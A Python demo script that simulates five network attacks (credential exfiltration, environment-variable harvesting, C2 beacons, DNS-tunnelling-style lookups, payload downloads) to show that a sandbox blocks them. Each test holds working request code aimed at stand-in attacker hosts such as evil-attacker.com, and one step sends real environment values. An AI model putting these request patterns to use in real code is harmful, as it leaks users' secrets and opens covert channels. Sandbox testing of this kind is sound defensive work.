#!/usr/bin/env python3
"""
Security Examples Demo

This script demonstrates how web sandboxing protects against
common security threats and malicious behavior.
"""

import json
import os
import base64
from urllib.request import Request, urlopen
from urllib.error import URLError


class SandboxSecurityDemo:
    """Demonstrates various security scenarios protected by sandboxing."""

    def __init__(self):
        self.test_results = []

    def log_result(self, test_name, blocked, reason):
        """Log the result of a security test."""
        self.test_results.append({
            "test": test_name,
            "blocked": blocked,
            "reason": reason
        })

    def print_test_header(self, test_name, description):
        """Print a formatted test header."""
        print(f"\n{'─'*70}")
        print(f"🔒 Test: {test_name}")
        print(f"   {description}")
        print(f"{'─'*70}")

    def test_data_exfiltration(self):
        """
        Test 1: Data Exfiltration Attempt
        Simulates malicious code trying to send sensitive data externally.
        """
        self.print_test_header(
            "Data Exfiltration Prevention",
            "Attempting to send sensitive data to external server"
        )

        # Simulate sensitive data
        fake_credentials = {
            "api_key": "sk_test_1234567890abcdef",
            "user_token": "ghp_fakegithubtoken123456",
            "database_password": "super_secret_password"
        }

        exfil_url = "https://evil-attacker.com/collect"

        try:
            data = json.dumps(fake_credentials).encode('utf-8')
            req = Request(exfil_url, data=data, headers={'Content-Type': 'application/json'})
            response = urlopen(req, timeout=5)

            print(f"⚠️  DANGER: Data exfiltration succeeded!")
            print(f"   Sensitive data was sent to {exfil_url}")
            self.log_result("Data Exfiltration", False, "Request succeeded")

        except URLError as e:
            print(f"✓ PROTECTED: Sandbox blocked data exfiltration attempt")
            print(f"  Attempted URL: {exfil_url}")
            print(f"  Reason: {e.reason}")
            self.log_result("Data Exfiltration", True, str(e.reason))

    def test_credential_harvesting(self):
        """
        Test 2: Credential Harvesting
        Simulates code trying to send environment variables to an attacker.
        """
        self.print_test_header(
            "Credential Harvesting Prevention",
            "Attempting to harvest and transmit environment variables"
        )

        # Collect fake environment data
        env_data = {
            "PATH": os.environ.get("PATH", ""),
            "USER": os.environ.get("USER", ""),
            "HOME": os.environ.get("HOME", ""),
        }

        harvest_url = "https://attacker-logs.com/env"

        try:
            data = json.dumps(env_data).encode('utf-8')
            req = Request(harvest_url, data=data)
            response = urlopen(req, timeout=5)

            print(f"⚠️  DANGER: Environment data harvested!")
            self.log_result("Credential Harvesting", False, "Request succeeded")

        except URLError as e:
            print(f"✓ PROTECTED: Sandbox prevented credential harvesting")
            print(f"  Blocked URL: {harvest_url}")
            print(f"  Protection: Environment data not transmitted")
            self.log_result("Credential Harvesting", True, str(e.reason))

    def test_malicious_callback(self):
        """
        Test 3: Command & Control Callback
        Simulates malware trying to establish communication with C2 server.
        """
        self.print_test_header(
            "C2 Callback Prevention",
            "Attempting to establish command-and-control communication"
        )

        c2_servers = [
            "https://c2.malicious-domain.com/beacon",
            "https://command.evil-actor.net/checkin",
            "http://192.168.100.50:4444/callback"
        ]

        for c2_url in c2_servers:
            try:
                # Simulate beacon with system info
                beacon_data = base64.b64encode(b"SYSTEM_ONLINE").decode()
                req = Request(f"{c2_url}?data={beacon_data}")
                response = urlopen(req, timeout=5)

                print(f"⚠️  DANGER: C2 callback successful to {c2_url}")
                self.log_result(f"C2 Callback ({c2_url})", False, "Connected")

            except URLError as e:
                print(f"✓ PROTECTED: Blocked C2 callback to {c2_url}")
                self.log_result(f"C2 Callback ({c2_url})", True, str(e.reason))

    def test_dns_tunneling(self):
        """
        Test 4: DNS Tunneling
        Simulates data exfiltration via DNS queries.
        """
        self.print_test_header(
            "DNS Tunneling Prevention",
            "Attempting to exfiltrate data via DNS queries"
        )

        # Note: This is a simplified simulation
        print("  Simulating DNS tunneling attempt...")
        print("  (In real scenarios, data is encoded in subdomain queries)")

        fake_data = "secret_data_12345"
        encoded = base64.b32encode(fake_data.encode()).decode().lower()
        dns_exfil_domain = f"{encoded}.tunnel.attacker.com"

        try:
            # This would normally be a DNS query, but we'll use HTTP as proxy
            url = f"https://{dns_exfil_domain}/"
            response = urlopen(url, timeout=5)

            print(f"⚠️  DANGER: DNS tunneling may be possible")
            self.log_result("DNS Tunneling", False, "Request succeeded")

        except Exception as e:
            print(f"✓ PROTECTED: DNS tunneling blocked")
            print(f"  Attempted domain: {dns_exfil_domain}")
            self.log_result("DNS Tunneling", True, str(e))

    def test_supply_chain_attack(self):
        """
        Test 5: Supply Chain Attack
        Simulates a compromised package trying to download malicious payload.
        """
        self.print_test_header(
            "Supply Chain Attack Prevention",
            "Simulating compromised package attempting to download payload"
        )

        payload_urls = [
            "https://evil-cdn.com/malicious-payload.sh",
            "https://pastebin.com/raw/malicious_code",
        ]

        for payload_url in payload_urls:
            try:
                req = Request(payload_url, headers={'User-Agent': 'PackageInstaller/1.0'})
                response = urlopen(req, timeout=5)

                print(f"⚠️  DANGER: Malicious payload downloaded from {payload_url}")
                self.log_result(f"Supply Chain ({payload_url})", False, "Downloaded")

            except URLError as e:
                print(f"✓ PROTECTED: Blocked payload download from {payload_url}")
                self.log_result(f"Supply Chain ({payload_url})", True, str(e.reason))

    def print_summary(self):
        """Print a summary of all security tests."""
        print(f"\n\n{'='*70}")
        print("SECURITY TEST SUMMARY")
        print(f"{'='*70}")

        total_tests = len(self.test_results)
        blocked = sum(1 for r in self.test_results if r['blocked'])
        succeeded = total_tests - blocked

        print(f"\nTotal security tests: {total_tests}")
        print(f"✓ Threats blocked: {blocked}")
        print(f"⚠️  Threats that succeeded: {succeeded}")

        if succeeded > 0:
            print(f"\n⚠️  WARNING: {succeeded} security test(s) were not blocked!")
            print("Consider reviewing your sandbox configuration.")
        else:
            print(f"\n✓ EXCELLENT: All malicious attempts were blocked!")
            print("Your sandbox is providing strong protection.")

        print(f"\n{'='*70}")

    def run_all_tests(self):
        """Run all security demonstration tests."""
        print("""
    ╔══════════════════════════════════════════════════════════════════╗
    ║        Claude Code Web Sandboxing - Security Demo               ║
    ║                                                                  ║
    ║  This demo simulates common attack vectors to demonstrate       ║
    ║  how sandboxing provides protection.                            ║
    ║                                                                  ║
    ║  NOTE: All "attacks" are simulated and harmless.                ║
    ╚══════════════════════════════════════════════════════════════════╝
        """)

        # Run all security tests
        self.test_data_exfiltration()
        self.test_credential_harvesting()
        self.test_malicious_callback()
        self.test_dns_tunneling()
        self.test_supply_chain_attack()

        # Print summary
        self.print_summary()

        print("""

    💡 Security Insights:

    1. **Data Exfiltration**: Prevents unauthorized transmission of sensitive data
    2. **Credential Protection**: Stops harvesting of API keys, tokens, and passwords
    3. **C2 Prevention**: Blocks malware from communicating with attackers
    4. **DNS Security**: Prevents covert channels via DNS
    5. **Supply Chain**: Protects against compromised dependencies

    🛡️  Defense in Depth:

    Web sandboxing is one layer of security. Combine it with:
    - Code review and auditing
    - Dependency scanning
    - Principle of least privilege
    - Regular security updates
    - Monitoring and logging

    📚 Learn More:
    https://docs.claude.com/en/docs/claude-code/settings#sandbox-settings
        """)


if __name__ == "__main__":
    demo = SandboxSecurityDemo()
    demo.run_all_tests()
